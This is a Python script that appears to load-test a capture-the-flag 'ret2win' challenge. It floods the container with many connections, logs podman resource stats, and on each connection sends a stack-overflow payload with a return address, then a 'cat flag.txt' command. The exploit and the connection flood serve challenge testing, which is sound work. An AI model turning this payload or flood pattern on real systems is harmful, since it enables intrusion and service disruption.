#!/usr/bin/env python3
"""usage: load.py HOST PORT WIN_ADDR_HEX [CONNECTIONS] [RAMP_SECONDS]
Opens many connections, holds them idle at the prompt, then solves on all of them."""
import asyncio, struct, subprocess, sys, time

host, port, win = sys.argv[1], int(sys.argv[2]), int(sys.argv[3], 16)
n = int(sys.argv[4]) if len(sys.argv) > 4 else 200
ramp = float(sys.argv[5]) if len(sys.argv) > 5 else 10.0

def stats(label):
    out = subprocess.run(["podman", "stats", "--no-stream", "--format",
                          "mem={{.MemUsage}} pids={{.PIDs}} cpu={{.CPUPerc}}", "chal-ret2win"],
                         capture_output=True, text=True).stdout.strip()
    print(f"[{label}] {out}", flush=True)

async def connect(i):
    await asyncio.sleep(i * ramp / n)
    t = time.monotonic()
    r, w = await asyncio.open_connection(host, port)
    await asyncio.wait_for(r.readuntil(b"name?\n"), 60)
    return r, w, time.monotonic() - t

async def solve(r, w):
    t = time.monotonic()
    w.write(b"A" * 40 + struct.pack("<Q", win)); await w.drain()
    await asyncio.sleep(1)
    w.write(b"cat flag.txt; echo; echo DONE\n"); await w.drain()
    out = await asyncio.wait_for(r.readuntil(b"DONE\n"), 90)
    if b"editaCTF{" not in out:
        raise RuntimeError(out)
    return time.monotonic() - t

def summary(name, xs):
    xs = sorted(xs)
    if xs:
        print(f"{name}: median {xs[len(xs)//2]:.2f}s  p95 {xs[int(len(xs)*.95)]:.2f}s  max {xs[-1]:.2f}s")

async def main():
    stats("before")
    res = await asyncio.gather(*(connect(i) for i in range(n)), return_exceptions=True)
    ok = [x for x in res if isinstance(x, tuple)]
    bad = [x for x in res if not isinstance(x, tuple)]
    print(f"connected {len(ok)}/{n}", *{repr(b) for b in bad})
    summary("time to prompt", [x[2] for x in ok])
    await asyncio.sleep(3); stats("holding")
    solves = await asyncio.gather(*(solve(r, w) for r, w, _ in ok), return_exceptions=True)
    good = [x for x in solves if isinstance(x, float)]
    print(f"solved {len(good)}/{len(ok)}", *list({repr(x)[:200] for x in solves if not isinstance(x, float)})[:3])
    summary("solve time (includes 1s sleep)", good)
    for _, w, _ in ok:
        w.close()
    await asyncio.sleep(8); stats("after close")

asyncio.run(main())
